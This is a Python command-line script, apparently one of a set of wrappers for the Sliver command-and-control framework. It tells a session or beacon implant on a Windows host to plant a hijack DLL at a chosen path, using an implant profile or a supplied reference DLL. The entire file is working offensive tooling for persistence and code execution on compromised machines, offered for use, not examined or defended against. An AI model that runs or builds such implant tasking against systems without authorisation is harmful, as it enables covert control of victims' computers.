#!/usr/bin/env python3
"""Perform a DLL hijack via the implant (Windows only)."""

import argparse, asyncio, json, os, sys
_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, _ROOT)
sys.path.insert(0, os.path.join(_ROOT, "venv", "lib", "python3.13", "site-packages"))
from google.protobuf.json_format import MessageToDict
from tools._client import get_client, interact_session, interact_beacon

def _pb(pb):
    return {} if pb is None else MessageToDict(pb, preserving_proto_field_name=True, always_print_fields_with_no_presence=True)

def build_parser():
    p = argparse.ArgumentParser(description="Perform a DLL hijack via the implant. Windows only.")
    p.add_argument("--config", default=None, help="Path to Sliver operator config file")
    p.add_argument("--implant-id", required=True, help="Session or beacon ID")
    p.add_argument("--implant-type", default="session", choices=["session", "beacon"])
    p.add_argument("--reference-dll-path", required=True, help="Path to the reference DLL on the target")
    p.add_argument("--target-location", required=True, help="Target path where the hijack DLL is placed")
    p.add_argument("--profile-name", default="", help="Implant profile name to generate the payload from")
    p.add_argument("--reference-dll-file", default=None, help="Local path to reference DLL binary (overrides profile)")
    return p

async def run(args):
    from sliver.protobuf import client_pb2
    reference_dll = b""
    if args.reference_dll_file:
        with open(args.reference_dll_file, "rb") as f:
            reference_dll = f.read()
    client = await get_client(args.config) if args.config else await get_client()
    if args.implant_type == "session":
        interactive = await interact_session(client, args.implant_id)
    else:
        interactive = await interact_beacon(client, args.implant_id)
    req = client_pb2.DllHijackReq(
        ReferenceDLLPath=args.reference_dll_path,
        TargetLocation=args.target_location,
        ProfileName=args.profile_name,
        ReferenceDLL=reference_dll,
    )
    result = await interactive._stub.HijackDLL(interactive._request(req), timeout=interactive.timeout)
    import asyncio as _asyncio
    if isinstance(result, _asyncio.Future):
        print(json.dumps({"status": "task_queued", "note": "Beacon task queued."}))
        return
    print(json.dumps(_pb(result), indent=2))

def main():
    args = build_parser().parse_args()
    try:
        asyncio.run(run(args))
    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(json.dumps({"error": type(e).__name__, "message": str(e)}), file=sys.stderr)
        sys.exit(1)

if __name__ == "__main__":
    main()
